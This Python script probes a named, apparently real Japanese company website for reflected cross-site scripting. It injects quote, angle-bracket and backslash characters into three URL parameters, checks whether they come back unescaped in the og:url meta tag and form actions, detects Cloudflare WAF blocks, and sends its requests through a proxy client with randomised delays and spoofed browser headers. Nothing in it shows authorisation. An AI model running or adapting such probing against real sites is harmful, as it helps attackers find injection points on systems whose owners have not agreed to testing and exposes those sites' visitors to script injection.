"""精确定位每个反射点的"上下文类型"，决定 XSS 是否成立。

判定标准（按 OWASP 分类）：
  A. HTML 属性值内（"..."）→ 需要能注入 " 才能逃出属性
  B. 单引号 JS 字符串内     → 需要能注入 ' 才逃出
  C. HTML 正文内           → 需要能注入 < 才起标签
  D. 已 JS 转义 / HTML 实体化 → 安全
"""
import re
import sys
from urllib.parse import quote

sys.path.insert(0, "/mnt/c/Heisenberg")
sys.stdout.reconfigure(encoding="utf-8")
from shield.proxy import Client

B = "https://marutaka-iryo.co.jp"

# (标签, URL 模板, 注入点代号)
TARGETS = [
    ("cat / og:url",    "/Form/Product/ProductDetail.aspx?shop=0&pid=B53511&bid=main&cat=%s", "cat"),
    ("errkbn / og:url", "/Form/Error.aspx?errkbn=%s", "errkbn"),
    ("pid / 404 og:url","/Form/Product/ProductDetail.aspx?shop=0&pid=%s&bid=main&cat=BOYSHS", "pid"),
]

TOKENS = [
    ("sq",     "'"),
    ("dq",     '"'),
    ("lt",     "<"),
    ("sq-esc", "\\"),
]

c = Client(rotate_every=0, min_gap=0.5, max_gap=1.0)
c.new_session()
c.get(B + "/", fetch_site="none")

for label, tmpl, param in TARGETS:
    print(f"\n{'=' * 66}\n### {label}")
    for tname, tok in TOKENS:
        url = B + (tmpl % quote(tok, safe=""))
        r = c.get(url, fetch_site="same-origin", referer=B + "/")
        t = r.text
        if "cf-alert" in t:
            print(f"  {tname:7} WAF-BLOCK")
            continue
        # 找 og:url 那一处
        m = re.search(r'<meta property="og:url" content="([^"]*)"', t)
        og = m.group(1) if m else None
        # 找 form action
        m2 = re.search(r'<form[^>]*action="([^"]*)"', t)
        act = m2.group(1) if m2 else None

        if og is None:
            print(f"  {tname:7} {r.status}  (no og:url)")
            continue
        # 判断注入点是否原样出现
        raw = tok in og
        if tok == "\\":
            raw = og.rstrip().endswith("\\")
        print(f"  {tname:7} {r.status:3} og_raw={raw!s:5} "
              f"tail={og[-45:]!r}")
        if act and tok in act:
            print(f"           action_tail={act[-40:]!r}")

        # 若注入 dq 后，og:url 属性是否被提前闭合
        if tok == '"':
            pre = og.split('"')[0]
            print(f"           attr_break={'YES' if '</meta' in t or '>' in pre else 'no'}")
